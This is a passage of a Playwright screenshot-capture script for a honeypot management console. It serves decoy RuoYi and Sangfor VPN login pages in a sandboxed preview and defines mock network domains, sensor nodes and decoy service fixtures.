// Deterministic 2880x1800 (1440x900 @ 2x) Retina console tour screenshot capture.
// Builds web/, launches vite preview on 127.0.0.1:0, intercepts /api/v1/**, stubs WS,
// captures all 27 README screenshots, and strips ancillary PNG chunks for public-assets.py.
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { mkdir, readFile, stat, writeFile } from 'node:fs/promises';
import { dirname, extname, join, posix, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { chromium } from 'playwright-core';
import { preview } from 'vite';

const scriptDir = dirname(fileURLToPath(import.meta.url));
const webRoot = resolve(scriptDir, '..');
const repoRoot = resolve(webRoot, '..');
const outDir = resolve(process.env.SCREENSHOTS_DIR || join(repoRoot, 'docs/screenshots'));

if (process.env.SKIP_WEB_BUILD !== '1') {
  execFileSync('npm', ['run', 'build'], { cwd: webRoot, stdio: 'inherit' });
}
await mkdir(outDir, { recursive: true });

const TRANSPARENT_PNG = Buffer.from(
  'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=',
  'base64',
);
const PREVIEW_SANDBOX_CSP = "default-src 'self' data: blob: 'unsafe-inline' 'unsafe-eval'; connect-src 'self'; img-src 'self' data: blob:; style-src 'self' 'unsafe-inline'; script-src 'self' 'unsafe-inline' 'unsafe-eval'; font-src 'self' data:; frame-src 'self'; frame-ancestors 'self'; form-action 'self'; object-src 'none'";

function inferLocalPersonaMime(filePath, buf) {
  if (buf.length >= 8 && buf.subarray(0, 8).equals(Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]))) return 'image/png';
  if (buf.length >= 3 && buf[0] === 0xff && buf[1] === 0xd8 && buf[2] === 0xff) return 'image/jpeg';
  if (buf.length >= 6 && (buf.subarray(0, 6).toString('ascii') === 'GIF87a' || buf.subarray(0, 6).toString('ascii') === 'GIF89a')) return 'image/gif';
  if (buf.length >= 4 && buf[0] === 0x00 && buf[1] === 0x00 && buf[2] === 0x01 && buf[3] === 0x00) return 'image/x-icon';
  if (buf.length >= 10 && buf[0] === 0x42 && buf[1] === 0x4d && buf[6] === 0 && buf[7] === 0 && buf[8] === 0 && buf[9] === 0) return 'image/bmp';
  const clean = filePath.split('？')[0].split('?')[0].toLowerCase();
  if (clean.endsWith('.css.php') || clean.endsWith('.css')) return 'text/css; charset=utf-8';
  if (clean.endsWith('.js.php') || clean.endsWith('js.jsp') || clean.endsWith('.js') || clean.endsWith('.mjs') || clean.endsWith('.csp')) return 'application/javascript; charset=utf-8';
  const ext = extname(clean);
  switch (ext) {
    case '.html': case '.htm': case '.xhtml': case '.jsp': case '.php': return 'text/html; charset=utf-8';
    case '.json': return 'application/json; charset=utf-8';
    case '.svg': return 'image/svg+xml';
    case '.ico': return 'image/x-icon';
    case '.png': return 'image/png';
    case '.jpg': case '.jpeg': return 'image/jpeg';
    case '.gif': return 'image/gif';
    case '.woff': return 'font/woff';
    case '.woff2': return 'font/woff2';
    case '.ttf': return 'font/ttf';
    case '.eot': return 'application/vnd.ms-fontobject';
    default: return 'application/octet-stream';
  }
}

function neutralizePreviewJS(src) {
  return src
    .replace(/\b([A-Za-z_$][\w$]*)\.top\.location\b/g, '$1.self.location')
    .replace(/\b([A-Za-z_$][\w$]*)\.parent\.location\b/g, '$1.self.location')
    .replace(/\bwindow\.parent\.document\b/g, 'window.self.document')
    .replace(/\b(?:top|parent)\.location(?:\.href)?\s*!==?\s*(?:window\.|self\.)?location(?:\.href)?\b/g, 'false')
    .replace(/\b(?:self|window)\s*(?:!==|!=)\s*(?:window\.)?top\b/g, 'false')
    .replace(/\b(?:window\.)?top\s*(?:!==|!=)\s*(?:self|window)\b/g, 'false')
    .replace(/\bwindow\.top\b/g, 'window.self')
    .replace(/\btop\.location\b/g, 'self.location')
    .replace(/\bparent\.location\b/g, 'self.location')
    .replace(/\btop\.frames\b/g, 'self.frames');
}

function rewritePreviewCSS(src, prefix) {
  return src.replace(/url\(\s*(["']?)(\/[^*)\s"'][^)\s"']*)\s*(["']?)\s*\)/gi, (m, q1, p, q2) => {
    if (p.startsWith('//') || p.startsWith(prefix + '/')) return m;
    return `url(${q1}${prefix}${p}${q2})`;
  });
}

function transformPreviewHTML(src, prefix) {
  const shim = `<script>(function(P){try{window.localStorage.getItem("_")}catch(e){var mk=function(){var s=Object.create(null);return{getItem:function(k){return Object.prototype.hasOwnProperty.call(s,k)?s[k]:null},setItem:function(k,v){s[k]=String(v)},removeItem:function(k){delete s[k]},clear:function(){s=Object.create(null)},key:function(i){return Object.keys(s)[i]||null},get length(){return Object.keys(s).length}}};try{Object.defineProperty(window,"localStorage",{value:mk(),configurable:true});Object.defineProperty(window,"sessionStorage",{value:mk(),configurable:true})}catch(_){}}try{if(window.history){var ps=history.pushState,rs=history.replaceState;history.pushState=function(){try{return ps.apply(this,arguments)}catch(_){}};history.replaceState=function(){try{return rs.apply(this,arguments)}catch(_){}}}}catch(_){}var rw=function(u){return typeof u==="string"&&u.length>0&&u.charCodeAt(0)===47&&u.charCodeAt(1)!==47&&u.indexOf(P)!==0?P+u:u};if(window.fetch){var of=window.fetch;window.fetch=function(i,init){return of.call(this,typeof i==="string"?rw(i):i,init)}}if(window.XMLHttpRequest){var oo=XMLHttpRequest.prototype.open;XMLHttpRequest.prototype.open=function(){if(arguments.length>1)arguments[1]=rw(arguments[1]);return oo.apply(this,arguments)}}})(${JSON.stringify(prefix)});</script>`;
  let out = src
    .replace(/\b(href|src|action|poster|background|data-src)(\s*=\s*)(["'])(\/[^"']*)\3/gi, (m, attr, eq, q, p) => {
      if (p.startsWith('//') || p.startsWith(prefix + '/') || p === prefix) return m;
      return `${attr}${eq}${q}${prefix}${p}${q}`;
    })
    .replace(/\b(href|src|action|poster|background)(\s*=\s*)(\/[^\s>"']+)/gi, (m, attr, eq, p) => {
      if (p === '/>' || p.startsWith('//') || p.startsWith(prefix + '/')) return m;
      return `${attr}${eq}${prefix}${p}`;
    });
  out = rewritePreviewCSS(out, prefix);
  out = neutralizePreviewJS(out);
  if (/<head(?:\s[^>]*)?>/i.test(out)) {
    return out.replace(/<head(?:\s[^>]*)?>/i, (tag) => tag + shim);
  }
  return shim + out;
}

async function serveLocalPersonaAsset(route, url, code, prefix) {
  const rootDir = resolve(repoRoot, 'honeypot-templates-server/services', code, 'root');
  let rawRel = url.pathname.slice(prefix.length) || '/index.html';
  try {
    rawRel = decodeURIComponent(rawRel);
  } catch {
    // keep raw path if malformed percent sequence
  }
  const cleaned = posix.normalize('/' + rawRel).replace(/^\/+/, '') || 'index.html';
  const rawQuery = url.search ? url.search.slice(1) : '';
  const dirPart = posix.dirname(cleaned);
  const basePart = posix.basename(cleaned);
  const extPart = posix.extname(basePart);
  const stemPart = extPart ? basePart.slice(0, -extPart.length) : basePart;

  const baseCandidates = [];
  if (rawQuery) {
    baseCandidates.push(`${cleaned}？${rawQuery}`);
    if (extPart) baseCandidates.push(posix.join(dirPart, `${stemPart}_${rawQuery}${extPart}`));
    baseCandidates.push(`${cleaned}_${rawQuery}`, posix.join(cleaned, `${rawQuery}.html`));
  }
  baseCandidates.push(cleaned);
  const candidates = [];
  for (const cand of baseCandidates) {
    candidates.push(cand, posix.join(cand, 'index.html'));
  }

  const headers = {
    'X-Frame-Options': 'SAMEORIGIN',
    'Content-Security-Policy': PREVIEW_SANDBOX_CSP,
    'Access-Control-Allow-Origin': '*',
    'Referrer-Policy': 'no-referrer',
    'Cache-Control': 'private, no-store',
  };

  for (const rel of candidates) {
    const abs = resolve(rootDir, rel);
    if (!abs.startsWith(rootDir + '/')) continue;
    try {
      const info = await stat(abs);
      if (!info.isFile()) continue;
      const buf = await readFile(abs);
      const ct = inferLocalPersonaMime(abs, buf);
      if (ct.startsWith('text/html') && !ct.startsWith('image/')) {
        return route.fulfill({ status: 200, headers, contentType: ct, body: transformPreviewHTML(buf.toString('utf8'), prefix) });
      }
      if (ct.startsWith('text/css')) {
        return route.fulfill({ status: 200, headers, contentType: ct, body: rewritePreviewCSS(buf.toString('utf8'), prefix) });
      }
      if (ct.includes('javascript')) {
        return route.fulfill({ status: 200, headers, contentType: ct, body: neutralizePreviewJS(buf.toString('utf8')) });
      }
      return route.fulfill({ status: 200, headers, contentType: ct, body: buf });
    } catch {
      // try next candidate
    }
  }

  const lower = cleaned.toLowerCase();
  if (lower.endsWith('.js') || lower.endsWith('.csp')) {
    return route.fulfill({ status: 200, headers, contentType: 'application/javascript; charset=utf-8', body: '/* offline preview stub */' });
  }
  if (lower.endsWith('.css')) {
    return route.fulfill({ status: 200, headers, contentType: 'text/css; charset=utf-8', body: '/* offline preview stub */' });
  }
  if (lower.endsWith('.json')) {
    return route.fulfill({ status: 200, headers, contentType: 'application/json; charset=utf-8', body: '{}' });
  }
  return route.fulfill({ status: 200, headers, contentType: 'image/png', body: TRANSPARENT_PNG });
}

const ruoyiPortalHTML = await readFile(join(repoRoot, 'honeypot-templates-server/services/ruoyi/root/index.html'), 'utf8');
const sangforPortalHTML = await readFile(join(repoRoot, 'honeypot-templates-server/services/sangfor-vpn/root/index.html'), 'utf8');

const webPersonaShowcasePageHTML = `<!doctype html>
<html lang="zh-CN">
<head>
<meta charset="utf-8">
<title>Honeynet Production Web Honeypot Personas</title>
<style>
*{box-sizing:border-box}
body{margin:0;width:1440px;height:900px;overflow:hidden;background:linear-gradient(145deg,#0b1120 0%,#111c33 55%,#0f172a 100%);color:#f8fafc;font:13px/1.5 -apple-system,BlinkMacSystemFont,"PingFang SC","Microsoft YaHei",system-ui,sans-serif;display:flex;flex-direction:column}
.hdr{padding:18px 28px 14px;border-bottom:1px solid rgba(148,163,184,.18);display:flex;align-items:center;justify-content:space-between;background:rgba(15,23,42,.62)}
.hdr-left{display:flex;align-items:center;gap:12px}
.mark{width:34px;height:34px;border-radius:8px;background:linear-gradient(135deg,#e11d48,#f97316);display:grid;place-items:center;font-weight:800;font-size:15px;color:#fff;box-shadow:0 4px 14px rgba(225,29,72,.35)}
.hdr h1{margin:0;font-size:17px;font-weight:700;letter-spacing:.2px}
.hdr p{margin:2px 0 0;font-size:12px;color:#94a3b8}
.chips{display:flex;gap:8px;flex-wrap:wrap}
.chip{padding:4px 10px;border-radius:999px;font-size:11.5px;font-weight:600;border:1px solid rgba(148,163,184,.28);background:rgba(30,41,59,.75);color:#e2e8f0}
.chip.purple{border-color:rgba(192,132,252,.45);background:rgba(88,28,135,.38);color:#f3e8ff}
.chip.green{border-color:rgba(52,211,153,.45);background:rgba(6,78,59,.42);color:#d1fae5}
.grid{flex:1;display:grid;grid-template-columns:1fr 1fr;gap:22px;padding:20px 28px 22px;align-items:stretch}
.stage-card{background:rgba(15,23,42,.74);border:1px solid rgba(148,163,184,.22);border-radius:14px;padding:16px;display:flex;flex-direction:column;box-shadow:0 22px 50px rgba(0,0,0,.38)}
.stage-head{display:flex;align-items:flex-start;justify-content:space-between;gap:10px;margin-bottom:12px}
.step{display:inline-flex;align-items:center;gap:7px;font-size:14px;font-weight:700;color:#fff}
.step i{font-style:normal;width:22px;height:22px;border-radius:6px;background:#2563eb;color:#fff;display:inline-grid;place-items:center;font-size:12px}
.step.vpn i{background:#0d9488}
.sub{margin:3px 0 0;font-size:12px;color:#94a3b8}
.tag{font-size:11px;padding:3px 8px;border-radius:6px;background:rgba(37,99,235,.22);border:1px solid rgba(96,165,250,.35);color:#bfdbfe;white-space:nowrap;font-weight:600}
.tag.vpn{background:rgba(13,148,136,.24);border-color:rgba(45,212,191,.42);color:#ccfbf1}
.browser{flex:1;background:#fff;border-radius:10px;overflow:hidden;border:1px solid rgba(148,163,184,.3);display:flex;flex-direction:column}
.chrome{height:34px;background:#f1f5f9;border-bottom:1px solid #e2e8f0;padding:0 12px;display:flex;align-items:center;gap:10px}
.dots{display:flex;gap:5px}
.dots span{width:9px;height:9px;border-radius:50%}
.addr{flex:1;background:#fff;border:1px solid #cbd5e1;border-radius:5px;padding:2px 10px;font:11.5px/1.5 ui-monospace,SFMono-Regular,Menlo,monospace;color:#334155;display:flex;justify-content:space-between;align-items:center}
.addr em{font-style:normal;color:#059669;font-weight:600}
.viewport{position:relative;flex:1;overflow:hidden;background:#eef4fb}
.viewport iframe{position:absolute;top:0;left:0;width:1040px;height:812px;border:0;transform:scale(0.618);transform-origin:0 0;pointer-events:none}
.foot-meta{margin-top:12px;padding:10px 12px;border-radius:8px;background:rgba(30,41,59,.72);border:1px solid rgba(148,163,184,.18);display:flex;align-items:center;justify-content:space-between;font-size:11.5px;color:#cbd5e1}
.foot-meta code{background:rgba(15,23,42,.7);padding:2px 6px;border-radius:4px;color:#93c5fd;font-family:ui-monospace,SFMono-Regular,Menlo,monospace}
</style>
</head>
<body>
<header class="hdr">
  <div class="hdr-left">
    <div class="mark">HN</div>
    <div>
      <h1>67 套生产级高拟真 Web 蜜罐门户 · 原始响应头与静态资源零失真还原</h1>
      <p>完整多资源目录（HTML / CSS / JS / 字体 / 图形验证码）· 零合成 CSP 指纹 · 多协议凭据提取联动 Server 端染色溯源</p>
    </div>
  </div>
  <div class="chips">
    <span class="chip green">.res 原始响应头 &amp; 魔数 MIME 推断</span>
    <span class="chip purple">Form / JSON / Multipart / Basic / Bearer 捕获</span>
    <span class="chip">v0.31.2</span>
  </div>
</header>
<main class="grid">
  <section class="stage-card">
    <div class="stage-head">
      <div>
        <div class="step"><i>1</i><span>生产级后台管理门户 · 若依管理系统 (ruoyi)</span></div>
        <p class="sub">完整加载 Bootstrap / FontAwesome / Layer 样式脚本与背景视觉，XHR POST 自然返回认证失败提示</p>
      </div>
      <span class="tag">POST /login · web.credential</span>
    </div>
    <div class="browser">
      <div class="chrome">
        <div class="dots"><span style="background:#ef4444"></span><span style="background:#f59e0b"></span><span style="background:#10b981"></span></div>
        <div class="addr"><span>https://192.0.2.12:9213/</span><em>TLS 1.3 · 原始响应头</em></div>
      </div>
      <div class="viewport">
        <iframe sandbox="allow-scripts" referrerpolicy="no-referrer" title="ruoyi-login-portal" src="/__persona_site/ruoyi/index.html"></iframe>
      </div>
    </div>
    <div class="foot-meta">
      <span>多资源静态包：<code>30 项 CSS / JS / 字体 / 背景图</code></span>
      <span>元数据隔离：<code>.req / .res / meta.json / WEB-INF -&gt; 404</code></span>
    </div>
  </section>
  <section class="stage-card">
    <div class="stage-head">
      <div>
        <div class="step vpn"><i>2</i><span>企业级安全接入网关 · 深信服 SSL VPN (sangfor-vpn)</span></div>
        <p class="sub">支持带查询参数版本化资源寻址与真实网关界面还原，口令提交实时联动 Patient-Zero 失陷源溯源</p>
      </div>
      <span class="tag vpn">HTTPS/9091 · auth_attempt</span>
    </div>
    <div class="browser">
      <div class="chrome">
        <div class="dots"><span style="background:#ef4444"></span><span style="background:#f59e0b"></span><span style="background:#10b981"></span></div>
        <div class="addr"><span>https://192.0.2.12:9091/</span><em>TLS 1.3 · 零合成头指纹</em></div>
      </div>
      <div class="viewport" style="background:#f3f5f8">
        <iframe sandbox="allow-scripts" referrerpolicy="no-referrer" title="sangfor-vpn-portal" src="/__persona_site/sangfor-vpn/index.html"></iframe>
      </div>
    </div>
    <div class="foot-meta">
      <span>全字段别名识别：<code>username</code> / <code>svpn_name</code> / <code>j_username</code> / <code>os_username</code></span>
      <span>Server 端摄取实时匹配 Canary Breadcrumb 摘要</span>
    </div>
  </section>
</main>
</body>
</html>`;

// Keep only IHDR, IDAT, and IEND chunks so scripts/lib/public-assets.py passes.
function stripAncillaryPngChunks(raw) {
  const sig = raw.subarray(0, 8);
  assert.equal(sig.toString('hex'), '89504e470d0a1a0a', 'Invalid PNG signature');
  const kept = [sig];
  let pos = 8;
  let sawIHDR = false;
  let sawIEND = false;
  while (pos + 12 <= raw.length) {
    const length = raw.readUInt32BE(pos);
    const kind = raw.subarray(pos + 4, pos + 8).toString('ascii');
    const total = 12 + length;
    assert.ok(pos + total <= raw.length, `Truncated PNG chunk ${kind}`);
    const chunk = raw.subarray(pos, pos + total);
    if (kind === 'IHDR') {
      const width = chunk.readUInt32BE(8);
      const height = chunk.readUInt32BE(12);
      const colorType = chunk.readUInt8(17);
      assert.equal(width, 2880, `Expected PNG width 2880, got ${width}`);
      assert.equal(height, 1800, `Expected PNG height 1800, got ${height}`);
      assert.ok(colorType === 2 || colorType === 6, `Expected RGB/RGBA PNG, got colorType ${colorType}`);
      sawIHDR = true;
      kept.push(chunk);
    } else if (kind === 'IDAT') {
      kept.push(chunk);
    } else if (kind === 'IEND') {
      sawIEND = true;
      kept.push(chunk);
    }
    pos += total;
  }
  assert.ok(pos === raw.length && sawIHDR && sawIEND, 'Malformed PNG chunk stream');
  return Buffer.concat(kept);
}

const NOW = Date.now();
const isoAgo = (ms) => new Date(NOW - ms).toISOString();
const isoAhead = (ms) => new Date(NOW + ms).toISOString();
const dayKey = (daysAgo) => new Date(NOW - daysAgo * 86_400_000).toISOString().slice(0, 10);

const DEFAULT_DOMAIN_ID = '00000000-0000-4000-8300-000000000001';
const PROD_DOMAIN_ID = '00000000-0000-4000-8300-000000000120';
const DMZ_DOMAIN_ID = '00000000-0000-4000-8300-000000000010';
const OT_DOMAIN_ID = '00000000-0000-4000-8300-000000000030';
const VPC_DOMAIN_ID = '00000000-0000-4000-8300-000000000200';

const domains = [
  {
    id: PROD_DOMAIN_ID,
    slug: 'prod-core-vlan120',
    name: '生产核心 VLAN 120',
    kind: 'vlan',
    vlan: 120,
    vrf: 'vrf-prod',
    cidrs: ['10.20.0.0/24', '10.20.4.0/24'],
    protected_addrs: ['10.20.0.1', '10.20.0.2', '10.20.0.10', '10.20.4.1'],
    known_active_addrs: ['10.20.0.15', '10.20.0.18', '10.20.4.20', '10.20.4.25'],
    protected_count: 4,
    known_active_count: 4,
    relay_meta: { nat_egress_ips: ['198.51.100.10'] },
    node_count: 2,
    revision: 4,
  },
  {
    id: DMZ_DOMAIN_ID,
    slug: 'dmz-edge-vlan10',
    name: '互联网边界 DMZ',
    kind: 'dmz',
    vlan: 10,
    vrf: 'vrf-dmz',
    cidrs: ['192.0.2.0/24', '203.0.113.0/28'],
    protected_addrs: ['192.0.2.1', '192.0.2.2', '192.0.2.53'],
    known_active_addrs: ['192.0.2.10', '192.0.2.11', '192.0.2.20'],
    protected_count: 3,
    known_active_count: 3,
    relay_meta: {
      agent_public_url: 'https://relay-dmz.example.invalid:8443',
      proxy_url: 'http://proxy-dmz.example.invalid:3128',
      nat_egress_ips: ['203.0.113.2'],
    },
    node_count: 1,
    revision: 5,
  },
  {
    id: OT_DOMAIN_ID,
    slug: 'ot-isolated-vlan30',
    name: '工控隔离区 OT',
    kind: 'ot',
    vlan: 30,
    vrf: 'vrf-ot',
    cidrs: ['10.20.0.0/24'],
    protected_addrs: ['10.20.0.1', '10.20.0.5'],
    known_active_addrs: ['10.20.0.12', '10.20.0.14'],
    protected_count: 2,
    known_active_count: 2,
    relay_meta: { proxy_url: 'socks5://bastion-ot.example.invalid:1080' },
    node_count: 1,
    revision: 2,
  },
  {
    id: VPC_DOMAIN_ID,
    slug: 'cloud-vpc-east',
    name: '云上 VPC-East',
    kind: 'vpc',
    vrf: 'vpc-east',
    cidrs: ['10.20.0.0/24', '172.16.8.0/24'],
    protected_addrs: ['10.20.0.1', '172.16.8.1', '172.16.8.2'],
    known_active_addrs: ['172.16.8.10', '172.16.8.15'],
    protected_count: 3,
    known_active_count: 2,
    node_count: 1,
    revision: 3,
  },
  {
    id: DEFAULT_DOMAIN_ID,
    slug: 'default',
    name: '默认网络域',
    kind: 'flat',
    cidrs: ['172.16.0.0/24'],
    protected_addrs: ['172.16.0.1'],
    known_active_addrs: ['172.16.0.10'],
    protected_count: 1,
    known_active_count: 1,
    node_count: 0,
    revision: 1,
  },
];

const allCapabilities = [
  'pot.http', 'pot.https', 'pot.ssh', 'pot.mysql', 'pot.redis', 'pot.smb', 'pot.modbus', 'pot.web-template',
  'pot.sangfor-vpn', 'pot.oa', 'pot.oa-tongda', 'pot.ruoyi', 'pot.gitlab', 'pot.jenkins',
  'web.ai_defense', 'web.ai_interaction', 'web.ai_chat', 'terminal.ai_interaction',
  'decoy.model.configured', 'control.pot_receipt', 'control.darkip_receipt',
  'darkip.l3_sinkhole', 'darkip.freebind', 'sense.portscan',
];

const nodes = [
  {
    id: 'node-dmz-01',
    name: 'DMZ-Edge-01',
    group: '边界区',
    ip: '192.0.2.12',
    public_ip: '198.51.100.12',
    private_ips: ['192.0.2.12', '10.20.4.12'],
    address_mode: 'private',
    status: 'online',
    os: 'linux',
    arch: 'amd64',
    version: '0.31.2',
    transport_mode: 'relay',
    primary_domain_id: DMZ_DOMAIN_ID,
    primary_domain_name: '互联网边界 DMZ',
    domain_bindings: [
      { domain_id: DMZ_DOMAIN_ID, domain_name: '互联网边界 DMZ', interface_name: 'eth0', bind_ips: ['192.0.2.12'] },
      { domain_id: PROD_DOMAIN_ID, domain_name: '生产核心 VLAN 120', interface_name: 'ens192', bind_ips: ['10.20.4.12'] },
    ],
    interfaces: [
      { name: 'eth0', up: true, kind: 'physical', default_route: true, mac: '02:00:5e:10:01:01', mtu: 1500, ipv4_cidrs: ['192.0.2.12/24'] },
      { name: 'ens192', up: true, kind: 'vlan', default_route: false, mac: '02:00:5e:10:01:02', mtu: 1500, ipv4_cidrs: ['10.20.4.12/24'] },
    ],
    capabilities: allCapabilities,
    pot_revision: 12,
    pot_applied_revision: 12,
    pot_sync_status: 'synced',
    pot_synced_at: isoAgo(120_000),
    dark_ip_revision: 5,
    dark_ip_applied_revision: 5,
    dark_ip_sync_status: 'synced',
    sense: { enabled: true, actual_status: 'running', detections: 19 },
    queued_events: 420,
    delivery: { rate: 16, ack_ms: 18, queued_bytes: 284672, rejected: 0, write_failed: false, high: false, failures: 0, retry_after_ms: 0 },
    last_heartbeat_at: isoAgo(8_000),
    certificate_issued_at: isoAgo(30 * 86_400_000),
    certificate_expires_at: isoAhead(370 * 86_400_000),
    health: { state: 'healthy', reason: 'ok', observed_at: isoAgo(8_000), expires_at: isoAhead(82_000) },
  },
  {
    id: 'node-mac-02',
    name: 'Mac-GW-02',
    group: '核心区',
    ip: '10.20.0.21',
    public_ip: '',
    private_ips: ['10.20.0.21', '10.20.0.22'],
    address_mode: 'private',
    status: 'online',
    os: 'darwin',
    arch: 'arm64',
    version: '0.31.2',
    transport_mode: 'http_proxy',
    primary_domain_id: PROD_DOMAIN_ID,
    primary_domain_name: '生产核心 VLAN 120',
    domain_bindings: [
      { domain_id: PROD_DOMAIN_ID, domain_name: '生产核心 VLAN 120', interface_name: 'en0', bind_ips: ['10.20.0.21', '10.20.0.22'] },
    ],
    interfaces: [
      { name: 'en0', up: true, kind: 'physical', default_route: true, mac: '02:00:5e:20:02:01', mtu: 1500, ipv4_cidrs: ['10.20.0.21/24', '10.20.0.22/24'] },
      { name: 'utun4', up: true, kind: 'tunnel', default_route: false, mac: '02:00:5e:20:02:02', mtu: 1380, ipv4_cidrs: ['172.16.8.21/24'] },
    ],
    capabilities: ['pot.http', 'pot.https', 'pot.ssh', 'pot.mysql', 'pot.redis', 'web.ai_defense', 'web.ai_interaction', 'web.ai_chat', 'terminal.ai_interaction', 'decoy.model.configured', 'control.pot_receipt'],
    pot_revision: 12,
    pot_applied_revision: 12,
    pot_sync_status: 'synced',
    pot_synced_at: isoAgo(95_000),
    dark_ip_revision: 0,
    dark_ip_applied_revision: 0,
    sense: { enabled: false, actual_status: 'disabled', detections: 0 },
    queued_events: 0,
    delivery: { rate: 12, ack_ms: 24, queued_bytes: 0, rejected: 0, write_failed: false, high: false, failures: 0, retry_after_ms: 0 },
    last_heartbeat_at: isoAgo(12_000),
    certificate_issued_at: isoAgo(14 * 86_400_000),
    certificate_expires_at: isoAhead(386 * 86_400_000),
    health: { state: 'healthy', reason: 'ok', observed_at: isoAgo(12_000), expires_at: isoAhead(78_000) },
  },
  {
    id: 'node-win-03',
    name: 'Win-Core-03',
    group: '核心区',
    ip: '10.20.0.23',
    public_ip: '',
    private_ips: ['10.20.0.23'],
    address_mode: 'private',
    status: 'online',
    os: 'windows',
    arch: 'amd64',
    version: '0.31.2',
    transport_mode: 'direct',
    primary_domain_id: PROD_DOMAIN_ID,
    primary_domain_name: '生产核心 VLAN 120',
    domain_bindings: [
      { domain_id: PROD_DOMAIN_ID, domain_name: '生产核心 VLAN 120', interface_name: 'Ethernet0', bind_ips: ['10.20.0.23'] },
    ],
    interfaces: [
      { name: 'Ethernet0', up: true, kind: 'physical', default_route: true, mac: '02:00:5e:30:03:01', mtu: 1500, ipv4_cidrs: ['10.20.0.23/24'] },
    ],
    capabilities: ['pot.smb', 'pot.http', 'pot.redis', 'control.pot_receipt'],
    pot_revision: 12,
    pot_applied_revision: 12,
    pot_sync_status: 'synced',
    pot_synced_at: isoAgo(140_000),
    dark_ip_revision: 0,
    dark_ip_applied_revision: 0,
    sense: { enabled: false, actual_status: 'unsupported', detections: 0 },
    queued_events: 0,
    delivery: { rate: 10, ack_ms: 31, queued_bytes: 0, rejected: 0, write_failed: false, high: false, failures: 0, retry_after_ms: 0 },
    last_heartbeat_at: isoAgo(15_000),
    certificate_issued_at: isoAgo(21 * 86_400_000),
    certificate_expires_at: isoAhead(379 * 86_400_000),
    health: { state: 'healthy', reason: 'ok', observed_at: isoAgo(15_000), expires_at: isoAhead(75_000) },
  },
  {
    id: 'node-ot-04',
    name: 'OT-Sensor-04',
    group: '工控区',
    ip: '10.20.0.41',
    public_ip: '',
    private_ips: ['10.20.0.41'],
    address_mode: 'private',
    status: 'online',
    os: 'linux',
    arch: 'arm64',
    version: '0.31.2',
    transport_mode: 'socks5',
    primary_domain_id: OT_DOMAIN_ID,
    primary_domain_name: '工控隔离区 OT',
    domain_bindings: [
      { domain_id: OT_DOMAIN_ID, domain_name: '工控隔离区 OT', interface_name: 'eth0', bind_ips: ['10.20.0.41'] },
    ],
    interfaces: [
      { name: 'eth0', up: true, kind: 'physical', default_route: true, mac: '02:00:5e:40:04:01', mtu: 1500, ipv4_cidrs: ['10.20.0.41/24'] },
    ],
    capabilities: ['pot.modbus', 'pot.ssh', 'control.pot_receipt', 'control.darkip_receipt', 'darkip.l3_sinkhole', 'darkip.freebind', 'sense.portscan'],
    pot_revision: 12,
    pot_applied_revision: 12,
    pot_sync_status: 'synced',
    pot_synced_at: isoAgo(180_000),
    dark_ip_revision: 2,
    dark_ip_applied_revision: 2,
    dark_ip_sync_status: 'synced',
    sense: { enabled: true, actual_status: 'running', detections: 7 },
    queued_events: 0,
    delivery: { rate: 8, ack_ms: 42, queued_bytes: 0, rejected: 0, write_failed: false, high: false, failures: 0, retry_after_ms: 0 },
    last_heartbeat_at: isoAgo(18_000),
    certificate_issued_at: isoAgo(10 * 86_400_000),
    certificate_expires_at: isoAhead(390 * 86_400_000),
    health: { state: 'healthy', reason: 'ok', observed_at: isoAgo(18_000), expires_at: isoAhead(72_000) },
  },
];

const nodeMap = new Map(nodes.map((n) => [n.id, n]));

const potServices = [
  { code: 'ruoyi', name: '若依管理系统', category: 'OA系统', protocol: 'tcp', default_port: 9213, depth: '中交互', capability: 'pot.ruoyi', description: '内置高拟真 若依管理系统 Web 诱捕门户，完整还原真实响应头与多协议凭据捕获。' },
  { code: 'sangfor-vpn', name: '深信服 SSL VPN', category: '安全网关', protocol: 'tcp', default_port: 9091, depth: '中交互', capability: 'pot.sangfor-vpn', description: '内置高拟真 深信服 SSL VPN Web 诱捕门户，完整还原真实响应头与多协议凭据捕获。' },
  { code: 'oa', name: 'OA 办公系统', category: 'OA系统', protocol: 'tcp', default_port: 8089, depth: '中交互', capability: 'pot.oa', description: '内置高拟真 OA 办公系统 Web 诱捕门户，完整还原真实响应头与多协议凭据捕获。' },
  { code: 'oa-tongda', name: '通达 OA', category: 'OA系统', protocol: 'tcp', default_port: 9099, depth: '中交互', capability: 'pot.oa-tongda', description: '内置高拟真 通达 OA Web 诱捕门户，完整还原真实响应头与多协议凭据捕获。' },
  { code: 'https', name: 'Web 门户 (HTTPS)', category: 'Web 服务', protocol: 'tcp', default_port: 443, depth: '中交互', capability: 'pot.https', description: '模拟企业门户与登录接口，支持探测防护与动态业务交互。' },
  { code: 'http', name: 'HTTP 应用服务', category: 'Web 服务', protocol: 'tcp', default_port: 80, depth: '中交互', capability: 'pot.http', description: '通用 HTTP 诱捕服务，支持 WAF 牵引接入与 HMAC 归因校验。' },
  { code: 'ssh', name: 'SSH 远程终端', category: '系统终端', protocol: 'tcp', default_port: 22, depth: '高交互', capability: 'pot.ssh', description: '支持凭据捕获与只读模拟终端会话。' },
  { code: 'mysql', name: 'MySQL 数据库', category: '数据库', protocol: 'tcp', default_port: 3306, depth: '中交互', capability: 'pot.mysql', description: '模拟 MySQL 认证与基础 SQL 查询响应。' },
  { code: 'redis', name: 'Redis 缓存服务', category: '数据库', protocol: 'tcp', default_port: 6379, depth: '中交互', capability: 'pot.redis', description: '模拟 Redis AUTH 与常见键值读取命令。' },
  { code: 'smb', name: 'SMB 文件共享', category: '文件与内网', protocol: 'tcp', default_port: 445, depth: '中交互', capability: 'pot.smb', description: '捕获内网横向移动与共享枚举探测。' },
  { code: 'modbus', name: 'Modbus TCP 网关', category: '工控协议', protocol: 'tcp', default_port: 502, depth: '低交互', capability: 'pot.modbus', description: '模拟 PLC 寄存器读写探测，适用于 OT 隔离区。' },
  { code: 'web-template', name: '自定义 Web 模板', category: 'Web 服务', protocol: 'tcp', default_port: 8080, depth: '中交互', capability: 'pot.web-template', description: '加载受限静态伪装模板并提供实时沙箱预览与热重载。' },
];

const pots = [
  {
    id: 'pot-web-dmz',
    name: '财务门户 HTTPS',
    node_id: 'node-dmz-01',
    node: nodeMap.get('node-dmz-01'),
